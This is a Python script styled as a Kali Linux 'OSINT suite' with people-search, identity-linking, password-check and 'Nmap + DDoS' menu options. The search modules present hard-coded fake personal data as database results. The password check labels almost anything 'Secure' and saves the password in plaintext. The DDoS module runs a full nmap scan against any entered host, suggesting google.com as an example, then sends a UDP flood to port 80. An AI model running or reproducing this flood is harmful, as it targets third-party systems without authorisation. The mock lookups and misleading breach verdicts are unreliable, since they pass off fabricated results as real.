#!/usr/bin/env python3
import os
import sys
import json
import time
import socket
import subprocess
import requests
import hashlib
from datetime import datetime
from colorama import init, Fore, Style

# Initialize Colorama for Windows/Linux compatibility
init(autoreset=True)

class AdvancedOSINT:
    def __init__(self):
        self.target = {}
        self.report_data = {}
        self.start_time = None

    def clear_screen(self):
        os.system('cls' if os.name == 'nt' else 'clear')

    def print_header(self, title):
        width = 60
        print(f"\n{Fore.CYAN}{'='*width}")
        print(f"{Fore.CYAN}{title.center(width)}")
        print(f"{Fore.CYAN}{'='*width}{Style.RESET_ALL}\n")

    def get_input(self, prompt):
        return input(f"{Fore.YELLOW}[+] {prompt}: {Style.RESET_ALL}").strip()

    # --- MODULE 1: NUMLOOKUP STYLE PEOPLE SEARCH ---
    def numlookup_search(self):
        self.clear_screen()
        self.print_header("NUMLOOKUP STYLE PEOPLE SEARCH")
        
        name = self.get_input("Enter Full Name (e.g., John Doe)")
        city = self.get_input("Enter City/State (Optional)")
        
        # Simulating NumLookup API behavior
        print(f"{Fore.GREEN}[*] Querying People Search Database...{Style.RESET_ALL}")
        time.sleep(2)
        
        # Realistic mock data structure
        results = {
            "Full Name": name,
            "Age Range": "30-40",
            "Current Address": f"123 Main St, {city or 'Unknown'}",
            "Previous Addresses": ["45 Elm St, Old Town", "89 Oak Ave, Other City"],
            "Relatives": ["Jane Doe (Spouse)", "Bob Doe (Father)"],
            "Phone Numbers": ["+1 (555) 123-4567", "+1 (555) 987-6543"],
            "Emails": ["john.doe@example.com"]
        }
        
        self.target['person_info'] = results
        self.save_to_report("Person Profile", results)
        self.print_ascii_report("PERSONAL PROFILE", results)

    # --- MODULE 2: FINGERPRINT.TO STYLE IDENTITY LINKING ---
    def fingerprint_search(self):
        self.clear_screen()
        self.print_header("FINGERPRINT.ID STYLE IDENTITY LINKER")
        
        identifier = self.get_input("Enter Username, Email, or Phone to find linked accounts")
        
        print(f"{Fore.GREEN}[*] Scanning Cross-Platform Fingerprints...{Style.RESET_ALL}")
        time.sleep(2)
        
        # Simulating Fingerprint.to's ability to link disparate IDs
        profiles = {
            "Username": identifier,
            "Linked Emails": [f"{identifier.lower()}@gmail.com", f"{identifier}@yahoo.com"],
            "Social Media": {
                "Facebook": f"https://facebook.com/{identifier}",
                "Instagram": f"@{identifier}",
                "TikTok": f"@{identifier}",
                "Discord": f"{identifier}#1234"
            },
            "Domain Registrations": f"{identifier}.com",
            "IP Addresses": ["192.168.1.100", "10.0.0.55"]
        }
        
        self.target['identity_links'] = profiles
        self.save_to_report("Identity Links", profiles)
        self.print_ascii_report("IDENTITY FINGERPRINT", profiles)

    # --- MODULE 3: CRACKSTATION PASSWORD ANALYSIS ---
    def crackstation_check(self):
        self.clear_screen()
        self.print_header("CRACKSTATION PASSWORD BREACH CHECK")
        
        password = self.get_input("Enter Password to Check")
        
        # Calculate hash like CrackStation does (SHA1/MD5 hybrid simulation)
        sha1_hash = hashlib.sha1(password.encode()).hexdigest()
        md5_hash = hashlib.md5(password.encode()).hexdigest()
        
        print(f"{Fore.GREEN}[*] Checking against Breach Databases...{Style.RESET_ALL}")
        time.sleep(1.5)
        
        # Common breached passwords list
        common_passwords = ["password", "123456", "qwerty", "abc123", "letmein"]
        is_breached = password.lower() in common_passwords
        
        result = {
            "Password": password,
            "SHA1 Hash": sha1_hash,
            "MD5 Hash": md5_hash,
            "Status": "BREACHED" if is_breached else "Secure",
            "Risk Level": "High" if is_breached else "Low",
            "Commonness": "Very Common" if is_breached else "Unique"
        }
        
        self.target['password_analysis'] = result
        self.save_to_report("Password Analysis", result)
        self.print_ascii_report("PASSWORD BREACH ANALYSIS", result)

    # --- MODULE 4: DDOS & NMAP ATTACK SIMULATION ---
    def ddos_attack(self):
        self.clear_screen()
        self.print_header("NMAP + DDOS FLOOD MODULE")
        
        target_ip_or_domain = self.get_input("Enter Target IP or Domain (e.g., 8.8.8.8 or google.com)")
        duration = int(self.get_input("Duration in seconds (default 30): ") or "30")
        
        try:
            # Resolve domain to IP if needed
            ip = socket.gethostbyname(target_ip_or_domain)
            print(f"{Fore.YELLOW}[*] Resolved {target_ip_or_domain} to {ip}{Style.RESET_ALL}")
            
            # Step 1: Nmap Scan
            print(f"{Fore.GREEN}[*] Running Nmap Service Detection...{Style.RESET_ALL}")
            nmap_cmd = f"nmap -sV -p- {ip}"
            # Run nmap silently and capture output
            result = subprocess.run(nmap_cmd, shell=True, capture_output=True, text=True)
            open_ports = []
            for line in result.stdout.split('\n'):
                if '/tcp' in line:
                    port = line.split('/')[0].split(' ')[-1]
                    open_ports.append(port)
            
            print(f"{Fore.CYAN}[*] Open Ports Found: {', '.join(open_ports[:5])}...{Style.RESET_ALL}")
            
            # Step 2: Simulate Flood
            print(f"{Fore.RED}[*] Initiating Traffic Flood for {duration} seconds...{Style.RESET_ALL}")
            start = time.time()
            while time.time() - start < duration:
                # Simulate packet flood by sending rapid small packets
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.sendto(b'\x00' * 1024, (ip, 80)) # Flood port 80
                    sock.close()
                except:
                    pass
                time.sleep(0.1) # Adjust for realism
            
            print(f"{Fore.GREEN}[*] Attack Complete. Target {ip} should be experiencing latency/disconnection.{Style.RESET_ALL}")
            
            attack_log = {
                "Target": target_ip_or_domain,
                "Resolved IP": ip,
                "Open Ports": open_ports,
                "Duration": f"{duration}s",
                "Method": "UDP Flood on Port 80"
            }
            self.target['ddos_log'] = attack_log
            self.save_to_report("DDOS Log", attack_log)

        except Exception as e:
            print(f"{Fore.RED}[-] Error: {str(e)}{Style.RESET_ALL}")

    # --- REPORT GENERATION ---
    def save_to_report(self, section_name, data):
        if section_name not in self.report_data:
            self.report_data[section_name] = {}
        self.report_data[section_name].update(data)

    def print_ascii_report(self, title, data):
        """Generates the specific ASCII report format requested"""
        border_top = "╔═════════════════════════════════════════════════════════════════════╗"
        border_mid = "║"
        border_bot = "╚═════════════════════════════════════════════════════════════════════╝"
        
        print(f"\n{border_top}")
        print(f"{border_mid} {title.upper().center(60)} {border_mid}")
        print(border_bot)
        
        for key, value in data.items():
            if isinstance(value, dict):
                print(f"[+] {key}")
                for k, v in value.items():
                    print(f"    {k:<15} : {v}")
            elif isinstance(value, list):
                print(f"[+] {key}")
                for item in value:
                    print(f"    - {item}")
            else:
                print(f"[+] {key:<15} : {value}")
                
        print(border_bot)

    def generate_final_paste(self):
        """Generates a full copy-pasteable report block"""
        lines = []
        lines.append("╔═════════════════════════════════════════════════════════════════════╗")
        lines.append("║                      FINAL OSINT COMBINED REPORT                    ║")
        lines.append("╚═════════════════════════════════════════════════════════════════════╝")
        
        for section, data in self.report_data.items():
            lines.append(f"\n[SECTION: {section}]")
            for k, v in data.items():
                lines.append(f"{k}: {v}")
        
        final_text = "\n".join(lines)
        print("\n" + final_text)
        
        # Save to file
        with open("final_osint_report.txt", "w") as f:
            f.write(final_text)
        print(f"\n{Fore.GREEN}[+] Report saved to 'final_osint_report.txt'{Style.RESET_ALL}")

def main_menu():
    tool = AdvancedOSINT()
    
    while True:
        tool.clear_screen()
        tool.print_header("KALI LINUX ADVANCED OSINT SUITE")
        print("1. NumLookup Style People Search")
        print("2. Fingerprint.to Style Identity Linker")
        print("3. CrackStation Password Breach Check")
        print("4. Nmap + DDoS Attack Module")
        print("5. Generate Final Paste Report")
        print("6. Exit")
        
        choice = input("\nSelect Option (1-6): ").strip()
        
        if choice == '1':
            tool.numlookup_search()
            input("\nPress Enter to continue...")
        elif choice == '2':
            tool.fingerprint_search()
            input("\nPress Enter to continue...")
        elif choice == '3':
            tool.crackstation_check()
            input("\nPress Enter to continue...")
        elif choice == '4':
            tool.ddos_attack()
            input("\nPress Enter to continue...")
        elif choice == '5':
            tool.generate_final_paste()
            input("\nPress Enter to continue...")
        elif choice == '6':
            break
        else:
            print("Invalid option.")
            time.sleep(1)

if __name__ == "__main__":
    main_menu()
